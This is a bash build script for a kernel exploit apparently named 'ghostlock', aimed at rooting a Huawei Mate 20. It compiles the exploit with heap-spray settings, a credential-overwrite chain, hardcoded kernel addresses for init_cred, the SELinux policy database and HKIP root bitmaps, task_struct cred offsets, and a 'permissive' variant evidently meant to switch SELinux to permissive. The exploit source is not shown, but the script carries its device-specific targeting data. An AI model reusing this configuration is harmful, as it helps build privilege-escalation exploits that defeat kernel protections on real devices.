#!/bin/bash
# A2 variant (2026-12-29): adds -DGL_CHAIN_ROUTE_A_PERMISSIVE=1 + -DGL_LINK_POLICYDB.
# Output: build/ghostlock-*-routeA-perm (the pinned non-perm scripts stay untouched).
# The sha256 of THIS build is recorded in handoff/RUNBOOK-SHIZUKU-ROUTE-A-PERM.md §1;
# the 2026-12-27 sink-lock build (cb503baf...) was NOT reproduced this round: builds use -g,
# so DWARF embeds the build dir (comp_dir) and line numbers => sha is not comparable across
# build dirs / source versions (see handoff/RUNBOOK-SHIZUKU-ROUTE-A-PERM.md §1).

set -euo pipefail
DIAG="/home/fangqiyu/projects/mate20-root/work/diag/shizuku"
ROOT="/home/fangqiyu/projects/mate20-root"
CC="$ROOT/toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gcc"

mkdir -p "$DIAG/build"
cd "$DIAG"
$CC -O2 -g -Wall -Wextra -static -Iinclude -Wno-unused-parameter -Wno-sign-compare \
  -DGL_R9_SUPERVISOR -DGL_R7_TPL_CAPTURE=1 -DGL_R6_CAPTURE_PREP=1 -DKS_THREADS=1024 \
  -DGL_CARRIER_MCAST=1 -DGL_DEVICE_BUILD=1 -DGL_WAITER_OFF=0x58 -DGL_CARRIER_LEN=0x108 \
  -DGL_HKIP_PID_ZERO_COLLAT=1 -DGL_DEVICE_CLEANUP=1 -DGL_OFF_MM_TOTAL_VM=0xC8 \
  -DKS_SCAN=32768 -DGL_NO_SHRINK=1 -DGL_MIN_SLOT=0 -DGL_CHAIN_CRED=1 -DGL_CHAIN_PROBE=1 \
  -DGL_FIXED_GEOM=1 -DGL_FIXED_OBJS=36 -DGL_FIXED_OBJ_SIZE=896 -DGL_FORCE_UNIX_SPRAY=1 \
  -DSPRAY_BYTES=32448 -DGL_SPRAY_ORDER3=1 -DGL_HDR=0 -DSPRAY_BURST_MAX=4096 -DSPRAY_SOCKS=512 \
  -DGL_CAPTURE_OWNER=1 -DGL_SCHED_CAPTURE=1 -DKS_PILE_MIN_X=8 -DKS_PILE_ATTEMPTS=10 \
  -DGL_NO_KALLSYMS=1 -DGL_KS_WAIT_MS=3600000 \
  -DGL_LINK_RT_SCHED_CLASS=0xffffff800a35b430 -DGL_LINK_RANDOM_TABLE=0xffffff800b662220 \
  -DGL_LINK_INIT_CRED=0xffffff800b3d4060 -DGL_LINK_EMPTY_ZERO_PAGE=0xffffff800b873000 \
  -DGL_LINK_HKIP_UID_ROOT_BITS=0xffffff800ba71000 -DGL_LINK_HKIP_GID_ROOT_BITS=0xffffff800ba72000 \
  -DGL_OFF_REAL_CRED=0x7a8 -DGL_OFF_CRED=0x7b0 -DGL_OFF_MM_OWNER=0x328 \
  -DGL_TASK_HKIP_INDEX_OFF=0x5f8 \
  -DGL_CHAIN_ROUTE_A=1 -DGL_SHIZUKU_STARTER=1 \
  -DGL_CHAIN_ROUTE_A_PERMISSIVE=1 -DGL_LINK_POLICYDB=0xffffff800b9be4f8 \
  tools/ghostlock.c src/glstage.c -o build/ghostlock-dev-routeA-perm -pthread
sha256sum build/ghostlock-dev-routeA-perm
